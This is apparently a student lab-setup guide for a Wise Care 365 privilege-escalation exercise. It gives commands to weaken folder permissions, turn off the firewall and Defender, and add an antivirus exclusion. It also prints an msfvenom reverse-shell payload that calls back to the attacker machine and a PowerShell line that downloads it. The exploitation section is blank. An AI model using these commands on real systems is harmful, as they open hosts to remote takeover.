# CVE 50038 
Software Used:

Windows 10

Wise Care 365.5.6.7.568

## Build Steps
First setup and network a Windows 10 VM. This will be the target machine that will contain the vulnerability on it. 

Next download the Wise Care Cleaner installer from [here](https://www.exploit-db.com/exploits/50038). Run the installer with default settings. Once installation is finished run this command:

`icacls "C:\Program Files (x86)\Wise" /grant "BUILTIN\Users":W`

Next fully disable Windows Defender Firewalls by opening the Windows Defender Firewall with Advanced Security application, selecting "Windows Defender Firewall Properties" and make sure that the Firewall State is set to "Off" on the Domain Profile, Private Profile, and Public Profile. This will enable the attacker to be able to remote into the Windows 10 box without being blocked by the Firewall.

Now that the security has been turned off, create a base level user account by running the following command:

`net user gandalf gl@mdr1ng /add`

This is the vulnerable user level account the attackers will remote into. (Students have already cracked Gandalf's account in a previous lab.)

For the next step of setting up the vulnerable server you will actually need to make the attacker server before you can proceed. Create, setup, and network a Kali VM. Open a console as root, navigate to the directory "/var/www/html" and run the command:

`msfvenom -p windows/x64/shell_reverse_tcp LHOST=(Kali VM's IP address) LPORT=1337 -f exe -o Wise.exe`

This will create the reverse shell payload that the students will need to make to perform the exploit, but is is needed to set up the vulnerable windows 10 box because the file needs to be added to the exceptions list of Windows Defender Antivirus so it doesn't delete or quarantine the payload as soon as the attacker puts it on the vulnerable box or restarts it.

By creating the payload in this directory it can be downloaded onto the windows machine. Back on the Windows 10 box open the Windows Security app and navigate to the Virus and Threat Protection page. Select the "Manage settings" link and set Real-time protection to Off. Then, open a command prompt and run the following command:

`powershell -c "(new-object System.Net.WebClient).DownloadFile('http://(Kali Box's IP Address)/Wise.exe','C:\Program Files (x86)\Wise\Wise.exe')"`

Back in the Windows Security App, scroll further down on the Virus & threat protection settings page until you get to Exclusions. Select "Add or remove exclusions" then "+ Add an exclusion" and navigate to "C:\Program Files (x86)\Wise\" and select Wise.exe. Now Windows security will not automatically delete this file when the attacker tries to put it on the Windows 10 box. Manually delete Wise.exe so it will not be there when the attacker attempts this exploit.

_Insert step about enabling remote shutdowns._

## Exploitation Steps


